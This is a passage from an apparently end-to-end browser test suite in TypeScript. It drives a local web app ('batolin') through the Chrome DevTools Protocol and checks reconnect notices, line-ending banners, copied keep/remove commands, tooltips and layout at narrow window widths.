        sel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor(
        "document.querySelector('#territory-graph .t-node[data-seat=\"ui\"]') !== null",
      );
      await cdp.clickReal('#territory-graph .t-node[data-seat="ui"]');
      const count =
        '(document.getElementById("drawer-tx-scope").textContent.match(/\\((\\d+)\\)/) ?? [])[1]';
      await cdp.waitFor(count);
      const before = await cdp.eval<string>(count);
      const broken = 'document.getElementById("drawer-tx-broken")';
      const stale = 'document.getElementById("drawer-overview-pane").hasAttribute("data-stale")';
      assert.equal(await cdp.eval<boolean>(`${broken}.hidden`), true);

      const sockets = await cdp.eval<number>("window.__sockets.length");
      await cdp.eval("window.__sockets.at(-1).close()");
      await cdp.waitFor(`!${broken}.hidden && ${stale}`);
      assert.match(
        await cdp.eval<string>(`${broken}.textContent`),
        /^Not live since \d\d:\d\d: the connection to batolin was lost/,
      );
      assert.equal(await cdp.eval<string>(count), before, "what is shown stays");

      await cdp.waitFor(`window.__sockets.length > ${sockets} && ${broken}.hidden && !${stale}`);
      assert.equal(await cdp.eval<string>(count), before, "nothing twice");
      assert.deepEqual(cdp.pageErrors, []);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  // Fails if app.js does not draw what local.follow pushes of the lines about to be cleared here
  // (#731), or the page's head or a view lies over it.
  it("a line about to be cleared here is said at the top, and gone once it is kept", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          const Real = window.WebSocket;
          window.WebSocket = class extends Real {
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "local.follow") ${LOCAL_FOLLOWED}
              } catch {}
              super.send(frame);
            }
          };
          window.__push = (status) => window.__local.ws.dispatchEvent(new MessageEvent("message", {
            data: JSON.stringify({ type: "event", id: window.__local.id, event: { status } }),
          }));
        })();`,
      });
      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && window.__local?.given === true',
      );
      const note = 'document.getElementById("ending-lines")';
      assert.equal(await cdp.eval<boolean>(`${note}.hidden`), true);
      const at = Date.now();
      const line = {
        line: "old-line",
        by: "box",
        at: at / 1000,
        learned_at: at,
        clears_at: at + 6e8,
      };
      await cdp.eval(`window.__push(${JSON.stringify({ ending_lines: [line] })})`);
      await cdp.waitFor(`!${note}.hidden`);
      const text = await cdp.eval<string>(`${note}.textContent`);
      assert.match(text, /"old-line" was removed on your computer "box"/);
      assert.match(text, /batolin line keep old-line/);
      for (const view of ["now", "dev"]) {
        await cdp.click(`[data-view="${view}"]`);
        const onTop = await cdp.eval<boolean>(`(() => {
          const r = ${note}.getBoundingClientRect();
          return [r.left + 8, (r.left + r.right) / 2, r.right - 8].every((x) =>
            [r.top + 3, r.bottom - 3].every(
              (y) => document.elementFromPoint(x, y)?.closest("#ending-lines") !== null,
            ),
          );
        })()`);
        assert.equal(onTop, true, `nothing lies over it in ${view}`);
      }
      await cdp.eval("window.__push({ ending_lines: [] })");
      await cdp.waitFor(`${note}.hidden`);
      assert.deepEqual(cdp.pageErrors, []);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  // Fails if local.follow's `left_lines` (#996) is not shown across lines, is mislabeled as removed
  // by its owner or as a warning, fails to copy keep/remove commands, or stays after being cleared.
  it("another person's line one is no longer on is said at the top, copies keep/remove commands, and goes away once kept (#996)", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          const Real = window.WebSocket;
          window.WebSocket = class extends Real {
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "local.follow") ${LOCAL_FOLLOWED}
              } catch {}
              super.send(frame);
            }
          };
          window.__push = (status) => window.__local.ws.dispatchEvent(new MessageEvent("message", {
            data: JSON.stringify({ type: "event", id: window.__local.id, event: { status } }),
          }));
          window.__copied = [];
          Object.defineProperty(navigator, "clipboard", {
            configurable: true,
            value: {
              writeText: (text) => {
                window.__copied.push(text);
                return Promise.resolve();
              },
            },
          });
        })();`,
      });
      await cdp.send("Page.navigate", { url: `http://127.0.0.1:${demoPort}/` });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && window.__local?.given === true',
      );
      const note = 'document.getElementById("ending-lines")';
      assert.equal(await cdp.eval<boolean>(`${note}.hidden`), true);

      const leftItem = {
        line: "ops",
        owner: "lan:bob",
        at: Math.floor(Date.now() / 1000) - 1800,
      };
      await cdp.eval(`window.__push(${JSON.stringify({ left_lines: [leftItem] })})`);
      await cdp.waitFor(`!${note}.hidden`);

      const info = await cdp.eval<{
        text: string;
        isWarn: boolean;
        btnCount: number;
      }>(`(() => {
        const row = document.querySelector("#ending-lines > .top-note");
        return {
          text: document.getElementById("ending-lines").textContent ?? "",
          isWarn: Boolean(row?.classList.contains("is-warn")),
          btnCount: document.querySelectorAll("#ending-lines button").length,
        };
      })()`);
      assert.equal(info.isWarn, false, "left_lines note must not render as a time-limit warning");
      assert.equal(info.btnCount, 2);
      assert.match(info.text, /You take part in the line "ops" of "lan:bob" no more, since /);
      assert.match(info.text, /What is on this computer stays, as a line of its own\./);
      assert.match(info.text, /batolin line keep ops/);
      assert.match(info.text, /batolin line remove ops/);
      assert.doesNotMatch(info.text, /removed by its owner/i);
      assert.doesNotMatch(info.text, /about to be cleared/i);

      await cdp.eval('document.querySelectorAll("#ending-lines button").forEach((b) => b.click())');
      const copied = await cdp.eval<string[]>("window.__copied");
      assert.deepEqual(copied, ["batolin line keep ops", "batolin line remove ops"]);

      // Stays visible across line switches
      await cdp.eval(`(() => {
        const sel = document.getElementById("line-select");
        if (sel.options.length > 1) {
          sel.selectedIndex = (sel.selectedIndex + 1) % sel.options.length;
          sel.dispatchEvent(new Event("change", { bubbles: true }));
        }
      })()`);
      assert.equal(await cdp.eval<boolean>(`${note}.hidden`), false);

      // Hidden when cloud.state is "revoked" (4.13), and shown again otherwise
      await cdp.eval('window.__push({ cloud: { state: "revoked" } })');
      await cdp.waitFor(`${note}.hidden`);
      await cdp.eval('window.__push({ cloud: { state: "connected" } })');
      await cdp.waitFor(`!${note}.hidden`);

      await cdp.eval("window.__push({ left_lines: [] })");
      await cdp.waitFor(`${note}.hidden`);
      assert.deepEqual(cdp.pageErrors, []);
      assert.deepEqual(cdp.consoleErrors, []);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  // Fails if app.js does not ask for a line's refused names as it is shown, or for what was not
  // delivered as a seat's details open, or a seat's card does not show its count (#731).
  it("what was not delivered: in the seat's details, on its card, at the top of its line", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && document.getElementById("line-select")?.options.length > 0',
      );
      const show = (line: string) =>
        cdp.eval(`(() => {
          const sel = document.getElementById("line-select");
          sel.value = ${JSON.stringify(line)};
          sel.dispatchEvent(new Event("change", { bubbles: true }));
        })()`);
      const refused = 'document.getElementById("refused-names")';
      await show("solo-desk");
      await cdp.waitFor(`!${refused}.hidden`);
      assert.match(
        await cdp.eval<string>(`${refused}.textContent`),
        /^@helper is no longer a seat of this line here: your computer "alice-desktop" has that/,
      );
      await cdp.waitFor('document.querySelector(".t-lost title") !== null');
      assert.equal(
        await cdp.eval<string>('document.querySelector(".t-lost title").textContent'),
        "2 messages could not be put into this session",
      );
      await show("my-fleet");
      await cdp.waitFor(`${refused}.hidden`);
      await cdp.waitFor("document.querySelector('#territory-graph [data-seat=\"ui\"]') !== null");
      const card = '#territory-graph .t-node[data-seat="ui"]';
      await cdp.waitFor(`document.querySelector(${JSON.stringify(card)}) !== null`);
      await cdp.clickReal(card);
      await cdp.waitFor('!document.getElementById("seat-drawer").hidden');
      const lost = 'document.getElementById("drawer-lost")';
      await cdp.waitFor(`!${lost}.hidden`);
      assert.match(
        await cdp.eval<string>(`${lost}.textContent`),
        /To this seat.* · from @orch · "/,
      );
      assert.deepEqual(cdp.pageErrors, []);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  // Fails if a seat that is gone is noticed only as the page is drawn: a tab in the background draws
  // nothing, and an answer half written would go to whoever has the name next, without a word.
  it("the name goes to a new session while nothing is drawn: said beside the answer", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          const Real = window.WebSocket;
          window.WebSocket = class extends Real {
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "board.follow") ${BOARD_FOLLOWED}
              } catch {}
              super.send(frame);
            }
          };
          window.__push = (event) => window.__board.ws.dispatchEvent(new MessageEvent("message", {
            data: JSON.stringify({ type: "event", id: window.__board.id, event }),
          }));
        })();`,
      });
      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && !document.getElementById("for-you-pill").hidden && window.__board?.syncedLines?.["my-fleet"] === true',
      );
      const seatOf = 'document.querySelector(".fy-composer")?.dataset.fyComposeSeat';
      await cdp.click("#for-you-pill");
      // The demo's message of @ios: another test may have answered it by now, and that is no matter.
      const card = '.fy-card[data-for-you-id="01JF0000000000000000000001"]';
      const reply = `[...document.querySelectorAll('${card} button')].find((b) => b.textContent === "Reply")`;
      await cdp.waitFor(reply);
      await cdp.eval(`${reply}.click()`);
      await cdp.waitFor(seatOf);
      // The demo's @ios, on alice-desktop: it stays there, so that only the moment without tells.
      const [line, seat] = (await cdp.eval<string>(seatOf)).split(":");
      assert.deepEqual([line, seat], ["my-fleet", "ios"]);
      await cdp.eval(`(() => {
        const box = document.querySelector(".fy-composer textarea");
        box.value = "the first one";
        box.dispatchEvent(new Event("input", { bubbles: true }));
        // Both in one go: no draw between them.
        window.__push(${JSON.stringify({ type: "gone", line, seat })});
        window.__push(${JSON.stringify({ type: "status", line, status: { seat, state: "idle", user: "alice", session_id: "new", device_name: "alice-desktop" } })});
      })()`);
      await cdp.waitFor(
        '/has this name/.test(document.querySelector(".fy-other-seat")?.textContent ?? "")',
      );
      assert.equal(
        await cdp.eval<string>('document.querySelector(".fy-composer textarea").value'),
        "the first one",
      );
      assert.deepEqual(cdp.pageErrors, []);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("Overlay (/overlay): 3 tabs (needs/active/all), bead morph, zero console errors", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/overlay`);
    try {
      await cdp.waitFor('document.getElementById("ov-vessel") !== null');
      assert.equal(
        await cdp.eval<boolean>('document.getElementById("ov-tab-review") === null'),
        true,
        "review tab must not exist under 0034 API",
      );
      await cdp.eval('window.__batolinOverlay.onCommand("bead")');
      await cdp.waitFor('document.getElementById("ov-vessel").classList.contains("is-bead")');
      assert.deepEqual(cdp.pageErrors, [], `Overlay page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(
        cdp.consoleErrors,
        [],
        `Overlay console errors: ${cdp.consoleErrors.join("; ")}`,
      );
    } finally {
      await closePage(cdp, targetId);
    }
  });

  // Fails if in a window of some width a button of the page's head, or its status, lies under
  // something or outside, or the head lies over what the views have at their top (#713).
  it("a narrow window: all of the page's head in reach, nothing under it", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && !document.getElementById("for-you-pill").hidden && !document.getElementById("needs-pill").hidden',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor('document.getElementById("line-badges").childElementCount > 0');
      for (const width of [1470, 1100, 1040, 961, 960, 920, 801, 800, 640, 560, 480]) {
        await cdp.send("Emulation.setDeviceMetricsOverride", {
          width,
          height: 847,
          deviceScaleFactor: 1,
          mobile: false,
        });
        await cdp.waitFor(`window.innerWidth === ${width}`);
        const bad = await cdp.eval<string[]>(`(() => {
          const out = [];
          const check = (e, name) => {
            const b = e.getBoundingClientRect();
            if (b.width === 0) return;
            const at = document.elementFromPoint((b.left + b.right) / 2, (b.top + b.bottom) / 2);
            if (b.left < 0 || b.right > innerWidth + 0.5) out.push(name + " outside");
            else if (at === null || (at !== e && !e.contains(at))) out.push(name + " covered");
          };
          for (const e of document.querySelectorAll("header.top button, header.top #status")) {
            check(e, e.id || e.dataset.view);
          }
          const status = document.getElementById("status");
          if (status.scrollHeight > status.clientHeight + 1) out.push("status on several lines");
          const head = Math.max(...[...document.querySelectorAll("header.top > *")].map((e) => e.getBoundingClientRect().bottom));
          const under = document.querySelector(".canvas-controls").getBoundingClientRect().top;
          if (under < head) out.push("the board's controls under the head");
          // What comes over the page at a place of its own, below the head.
          for (const id of ["now-receipt", "history-popover", "notify-popover", "bg-popover", "live-nudge-bar"]) {
            const e = document.getElementById(id);
            const was = e.hidden;
            e.hidden = false;
            // Where it comes to rest: some of them drop in from above.
            if (parseFloat(getComputedStyle(e).top) < head) out.push(id + " over the head");
            e.hidden = was;
          }
          const was = [status.className, status.textContent];
          [status.className, status.textContent] = ["conn off", "reconnecting"];
          check(status, "status, not connected,");
          if (parseFloat(getComputedStyle(status).fontSize) === 0) out.push("no word for not connected");
          [status.className, status.textContent] = was;
          return out;
        })()`);
        assert.deepEqual(bad, [], `at ${width} px`);
      }
      assert.deepEqual(cdp.pageErrors, []);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  // Fails if `.triage-dock` lies over `.canvas-float-tr` (lens switch, seat counts, or board
  // controls) or either cannot be seen and clicked at narrower widths (#770).
  it("a narrower window: the triage bar and the board's buttons stay clear of each other (#770)", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor(
        '!document.getElementById("triage-dock").hidden && document.querySelectorAll("#canvas-meta .cm-pill").length >= 3',
      );

      for (const width of [1470, 1100, 1020, 900, 850, 800, 640, 480, 420]) {
        await cdp.send("Emulation.setDeviceMetricsOverride", {
          width,
          height: 847,
          deviceScaleFactor: 1,
          mobile: false,
        });
        await cdp.waitFor(`window.innerWidth === ${width}`);
        const bad = await cdp.eval<string[]>(`(() => {
          const out = [];
          const pill = document.querySelector("#triage-dock .triage-pill");
          const floatTr = document.querySelector(".canvas-float-tr");
          if (!pill || !floatTr) return ["missing triage-pill or canvas-float-tr"];
          const pb = pill.getBoundingClientRect();
          const fb = floatTr.getBoundingClientRect();
          const overlaps =
            pb.left < fb.right - 0.5 &&
            pb.right > fb.left + 0.5 &&
            pb.top < fb.bottom - 0.5 &&
            pb.bottom > fb.top + 0.5;
          if (overlaps) out.push("triage-pill overlaps canvas-float-tr");

          const checkReachable = (e, name) => {
            if (!e || e.hidden) return;
            const b = e.getBoundingClientRect();
            if (b.width === 0 || b.height === 0) return;
            if (b.left < -0.5 || b.right > innerWidth + 0.5) {
              out.push(name + " outside viewport");
              return;
            }
            const at = document.elementFromPoint((b.left + b.right) / 2, (b.top + b.bottom) / 2);
            if (at === null || (at !== e && !e.contains(at))) {
              out.push(name + " covered");
            }
          };

          checkReachable(pill, "triage-pill");
          for (const e of document.querySelectorAll(
            ".canvas-float-tr button:not([hidden]), #canvas-meta .cm-pill",
          )) {
            checkReachable(e, e.id || e.textContent?.trim() || "float-tr-item");
          }
          return out;
        })()`);
        assert.deepEqual(bad, [], `at ${width} px`);
      }

      // Actually click both `.triage-pill` and single wrench `#lens-perm-btn` at 850 px and 480 px
      for (const width of [850, 480]) {
        await cdp.send("Emulation.setDeviceMetricsOverride", {
          width,
          height: 847,
          deviceScaleFactor: 1,
          mobile: false,
        });
        await cdp.waitFor(`window.innerWidth === ${width}`);
        await cdp.clickReal("#lens-perm-btn");
        await cdp.waitFor(
          'document.getElementById("lens-perm-btn").classList.contains("is-on") && document.documentElement.dataset.canvasLens === "perm"',
        );
        await cdp.clickReal("#lens-perm-btn");
        await cdp.waitFor(
          '!document.getElementById("lens-perm-btn").classList.contains("is-on") && document.documentElement.dataset.canvasLens === "flow"',
        );
        await cdp.clickReal("#triage-dock .triage-pill");
        await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") !== null');
        // Board controls remain clickable while `.triage-stack` is expanded and clicking outside dismisses it
        await cdp.clickReal("#ctrl-active-only");
        await cdp.waitFor(
          'document.getElementById("ctrl-active-only").classList.contains("is-on") && !document.getElementById("ctrl-clear-focus").hidden && document.querySelector("#triage-dock .triage-stack") === null',
        );
        await cdp.clickReal("#ctrl-active-only");
        await cdp.waitFor(
          '!document.getElementById("ctrl-active-only").classList.contains("is-on") && document.getElementById("ctrl-clear-focus").hidden',
        );
        await cdp.clickReal("#triage-dock .triage-pill");
        await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") !== null');
        await cdp.clickReal("#triage-dock .triage-pill");
        await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") === null');
      }

      assert.deepEqual(cdp.pageErrors, []);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("renders New seat in Drafting-Line style with full-width directory combobox and custom porcelain selects", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor(
        '!document.getElementById("territory-viewport").hidden && document.getElementById("new-seat-btn") !== null',
      );
      await cdp.clickReal("#new-seat-btn");
      await cdp.waitFor(
        '!document.getElementById("seat-form-sheet").hidden && document.getElementById("seat-form-sheet").classList.contains("is-open") && document.getElementById("sf-cwd-btn") !== null',
      );
      await cdp.waitFor(
        'document.getElementById("seat-form-sheet").getAnimations().every((a) => a.playState !== "running")',
      );

      const layout = await cdp.eval<{
        sectionTitles: string[];
        chipCount: number;
        visibleNativeSelects: number;
        pickerBtnCount: number;
      }>(`(() => {
        const sheet = document.getElementById("seat-form-sheet");
        return {
          sectionTitles: Array.from(sheet.querySelectorAll(".sf-sec-title")).map((e) => (e.textContent ?? "").trim()),
          chipCount: sheet.querySelectorAll(".sf-chip, .sf-dir-chips").length,
          visibleNativeSelects: Array.from(sheet.querySelectorAll("select")).filter((s) => !s.classList.contains("sr-only-sel")).length,
          pickerBtnCount: sheet.querySelectorAll(".sf-select-btn").length,
        };
      })()`);
      assert.deepEqual(layout.sectionTitles, ["IDENTITY", "RUNTIME", "POLICY"]);
      assert.equal(layout.chipCount, 0, "must not render sprawling inline directory chips");
      assert.equal(
        layout.visibleNativeSelects,
        0,
        "must not render visible OS native <select> elements",
      );
      assert.equal(
        layout.pickerBtnCount,
        4,
        "Host, Account, When it runs, and Permission mode use custom pickers",
      );
      await cdp.screenshot("seat-form-drafting");

      // Open Working directory combobox dropdown: matches full combo width and stays unclipped on document.body.
      await cdp.clickReal("#sf-cwd-btn");
      await cdp.waitFor(
        'document.querySelector(".sf-dropdown[data-sf-dropdown=\\"sf-cwd\\"].is-visible") !== null',
      );
      await cdp.waitFor(
        'document.querySelector(".sf-dropdown[data-sf-dropdown=\\"sf-cwd\\"]").getAnimations().every((a) => a.playState !== "running")',
      );
      const ddCheck = await cdp.eval<{
        inBody: boolean;
        optionCount: number;
        widthDiff: number;
        inViewport: boolean;
      }>(`(() => {
        const dd = document.querySelector('.sf-dropdown[data-sf-dropdown="sf-cwd"]');
        const combo = document.getElementById("sf-cwd").closest(".sf-combo");
        const dr = dd.getBoundingClientRect();
        const cr = combo.getBoundingClientRect();
        return {
          inBody: dd.parentElement === document.body,
          optionCount: dd.querySelectorAll(".sf-dd-item").length,
          widthDiff: Math.abs(dr.width - cr.width),
          inViewport: dr.left >= 0 && dr.right <= window.innerWidth && dr.bottom <= window.innerHeight,
        };
      })()`);
      assert.equal(ddCheck.inBody, true);
      assert.ok(
        ddCheck.optionCount >= 1,
        `expected saved directories in dropdown: ${JSON.stringify(ddCheck)}`,
      );
      assert.ok(
        ddCheck.widthDiff <= 4,
        `dropdown width should match combobox width: ${JSON.stringify(ddCheck)}`,
      );
      assert.equal(ddCheck.inViewport, true);
      await cdp.screenshot("seat-form-cwd-dropdown");

      // Escape closes ONLY the open dropdown and keeps New seat open underneath.
      await cdp.eval(
        'document.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true, cancelable: true }))',
      );
      await cdp.waitFor('document.querySelector(".sf-dropdown") === null');
      assert.equal(
        await cdp.eval<boolean>('!document.getElementById("seat-form-sheet").hidden'),
        true,
        "first Escape must close only the dropdown, keeping New seat open",
      );

      // Reopen directory dropdown: typing a prefix while open highlights nothing and Enter keeps the typed text.
      await cdp.clickReal("#sf-cwd-btn");
      await cdp.waitFor('document.querySelector(".sf-dropdown .sf-dd-item") !== null');
      const fullSavedDir = await cdp.eval<string>(
        'document.querySelector(".sf-dropdown .sf-dd-item").dataset.value ?? ""',
      );
      const typedPrefix = fullSavedDir.length > 2 ? fullSavedDir.slice(0, -2) : fullSavedDir;
      await cdp.eval(`(() => {
        const inp = document.getElementById("sf-cwd");
        inp.focus();
        inp.value = ${JSON.stringify(typedPrefix)};
        inp.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      assert.equal(
        await cdp.eval<number>(
          'document.querySelectorAll(".sf-dropdown .sf-dd-item.is-hi").length',
        ),
        0,
        "typing in combobox while open must highlight no row",
      );
      await cdp.eval(`(() => {
        const inp = document.getElementById("sf-cwd");
        inp.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }));
      })()`);
      await cdp.waitFor('document.querySelector(".sf-dropdown") === null');
      assert.equal(
        await cdp.eval<string>('document.getElementById("sf-cwd").value'),
        typedPrefix,
        "Enter without arrow/pointer highlight must keep typed text",
      );

      // Reopen directory dropdown and pick the first item.
      await cdp.clickReal("#sf-cwd-btn");
      await cdp.waitFor('document.querySelector(".sf-dropdown .sf-dd-item") !== null');
      const pickedDir = await cdp.eval<string>(
        'document.querySelector(".sf-dropdown .sf-dd-item").dataset.value ?? ""',
      );
      await cdp.click(".sf-dropdown .sf-dd-item");
      await cdp.waitFor('document.querySelector(".sf-dropdown") === null');
      assert.equal(await cdp.eval<string>('document.getElementById("sf-cwd").value'), pickedDir);

      // Open When it runs custom picker and choose manual.
      await cdp.clickReal("#sf-run-btn");
      await cdp.waitFor(
        'document.querySelector(".sf-dropdown[data-sf-dropdown=\\"sf-run\\"].is-visible") !== null',
      );
      await cdp.waitFor(
        'document.querySelector(".sf-dropdown[data-sf-dropdown=\\"sf-run\\"]").getAnimations().every((a) => a.playState !== "running")',
      );
      await cdp.screenshot("seat-form-run-dropdown");
      await cdp.click('.sf-dropdown[data-sf-dropdown="sf-run"] .sf-dd-item[data-value="manual"]');
      await cdp.waitFor('document.querySelector(".sf-dropdown") === null');
      const runState = await cdp.eval<{ selectVal: string; btnText: string }>(`({
        selectVal: document.getElementById("sf-run").value,
        btnText: (document.getElementById("sf-run-btn").textContent ?? "").trim(),
      })`);
      assert.equal(runState.selectVal, "manual");
      assert.ok(
        runState.btnText.includes("manual"),
        `expected manual label in ${runState.btnText}`,
      );

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("keeps the message jump rail hidden on the very first frame for non-scrolling threads even without ResizeObserver (#1138)", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: "window.ResizeObserver = undefined;",
      });
      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor('document.querySelectorAll("#territory-graph [data-seat]").length >= 5');
      await cdp.click("#board-threads-btn");
      await cdp.waitFor(
        '!document.getElementById("board-threads-drawer").hidden && document.querySelectorAll("#tasks button.task").length >= 3 && Array.from(document.querySelectorAll("#tasks button.task")).some((b) => (b.textContent ?? "").includes("落地页"))',
      );

      const check = await cdp.eval<{
        fromRefsHidden: boolean;
        toRefsHidden: boolean;
        scrollHeight: number;
        clientHeight: number;
        railHidden: boolean;
        flashedVisible: boolean;
        overflowShown: boolean;
        overflowDots: number;
      }>(`(async () => {
        const rail = document.getElementById("thread-jump-rail");
        const body = document.getElementById("thread-body");
        const refs = document.getElementById("btd-refs-details");
        const btns = Array.from(document.querySelectorAll("#tasks button.task"));
        const targetBtn = btns.find((b) => (b.textContent ?? "").includes("落地页"));
        if (!targetBtn) {
          throw new Error(
            "Target non-scrolling thread not found; available: " +
              btns.map((b) => (b.textContent ?? "").trim().slice(0, 40)).join(" | "),
          );
        }
        // Pick a thread whose #btd-refs-details strip is visible (taller context strip -> smaller #thread-body)
        let refThreadBtn = null;
        for (const b of btns) {
          if (b === targetBtn) continue;
          b.click();
          await new Promise((r) => requestAnimationFrame(r));
          if (!refs.hidden) {
            refThreadBtn = b;
            break;
          }
        }
        if (!refThreadBtn) {
          throw new Error("Expected at least one thread with a visible #btd-refs-details strip");
        }
        const fromRefsHidden = refs.hidden;

        let flashedVisible = false;
        const mo = new MutationObserver(() => {
          if (!rail.hidden && body.scrollHeight <= body.clientHeight + 4) {
            flashedVisible = true;
          }
        });
        mo.observe(rail, { attributes: true, attributeFilter: ["hidden"] });
        targetBtn.click();
        await new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)));
        mo.disconnect();

        const scrollHeight = body.scrollHeight;
        const clientHeight = body.clientHeight;
        const railHidden = rail.hidden;
        const toRefsHidden = refs.hidden;

        // Verify genuinely overflowing threads still mount the rail immediately without ResizeObserver
        const prevMaxH = body.style.maxHeight;
        const prevFlex = body.style.flex;
        body.style.maxHeight = "96px";
        body.style.flex = "0 0 96px";
        refThreadBtn?.click();
        await new Promise((r) => requestAnimationFrame(r));
        targetBtn.click();
        await new Promise((r) => requestAnimationFrame(r));
        const overflowShown = !rail.hidden && body.scrollHeight > body.clientHeight + 4;
        const overflowDots = document.querySelectorAll("#thread-jump-rail .tx-rail-dot").length;
        body.style.maxHeight = prevMaxH;
        body.style.flex = prevFlex;

        return {
          fromRefsHidden,
          toRefsHidden,
          scrollHeight,
          clientHeight,
          railHidden,
          flashedVisible,
          overflowShown,
          overflowDots,
        };
      })()`);

      assert.equal(check.fromRefsHidden, false, "source thread should have visible refs strip");
      assert.equal(check.toRefsHidden, true, "target thread hides refs strip");
      assert.ok(
        check.scrollHeight <= check.clientHeight + 4,
        `expected target thread to fit without scrolling: ${check.scrollHeight}/${check.clientHeight}`,
      );
      assert.equal(
        check.railHidden,
        true,
        "jump rail must stay hidden without relying on ResizeObserver",
      );
      assert.equal(
        check.flashedVisible,
        false,
        "jump rail must not flash visible for even one frame",
      );
      assert.equal(
        check.overflowShown,
        true,
        "jump rail must still appear immediately when thread overflows",
      );
      assert.ok(check.overflowDots >= 2, `expected >= 2 rail dots, got ${check.overflowDots}`);
      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("shows visible hover tooltips on top and bottom icon buttons and dismisses Needs you / For you on outside clicks and Escape", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && !document.getElementById("for-you-pill").hidden',
      );

      // 1. Hover topbar icon button (`#quiet-toggle-btn`) and move onto its child `<svg>`:
      //    `#ui-tooltip` becomes genuinely opaque (`opacity > 0.9`, `.is-visible`) and stays visible.
      await cdp.hoverForUiTooltip("#quiet-toggle-btn", "Quiet mode (P0 alerts only)", {
        sweepFromEdge: true,
      });
      const topTip = await cdp.eval<{ text: string; above: boolean }>(`(() => {
        const tip = document.getElementById("ui-tooltip");
        return { text: tip.textContent ?? "", above: tip.classList.contains("is-above") };
      })()`);
      assert.equal(topTip.text, "Quiet mode (P0 alerts only)");
      assert.equal(topTip.above, false);

      // 2. Hover canvas zoom button (`#zoom-fit-btn`) and bottom-edge timeline toggle (`#tl-toggle-size`):
      //    bottom-edge control flips above (`.is-above`) within viewport bounds.
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor(
        '!document.getElementById("territory-viewport").hidden && document.querySelector("#territory-graph svg") !== null',
      );
      await cdp.hoverForUiTooltip("#zoom-fit-btn", "Fit to viewport (F)");

      const tlPt = await cdp.hoverForUiTooltip("#tl-toggle-size", "Expand timeline", {
        requireAbove: true,
      });
      const bottomTip = await cdp.eval<{ bottom: number; right: number; vw: number }>(`(() => {
        const r = document.getElementById("ui-tooltip").getBoundingClientRect();
        return { bottom: r.bottom, right: r.right, vw: window.innerWidth };
      })()`);
      assert.ok(
        bottomTip.bottom <= tlPt.top,
        `expected bottom-edge tooltip above button (${bottomTip.bottom} <= ${tlPt.top})`,
      );
      assert.ok(bottomTip.right <= bottomTip.vw, "tooltip must stay within right viewport edge");

      // Move pointer onto blank canvas: hides tooltip and restores `title` attribute.
      await cdp.send("Input.dispatchMouseEvent", { type: "mouseMoved", x: 10, y: 200 });
      await cdp.waitFor('document.getElementById("ui-tooltip").hidden');
      assert.equal(
        await cdp.eval<string>(
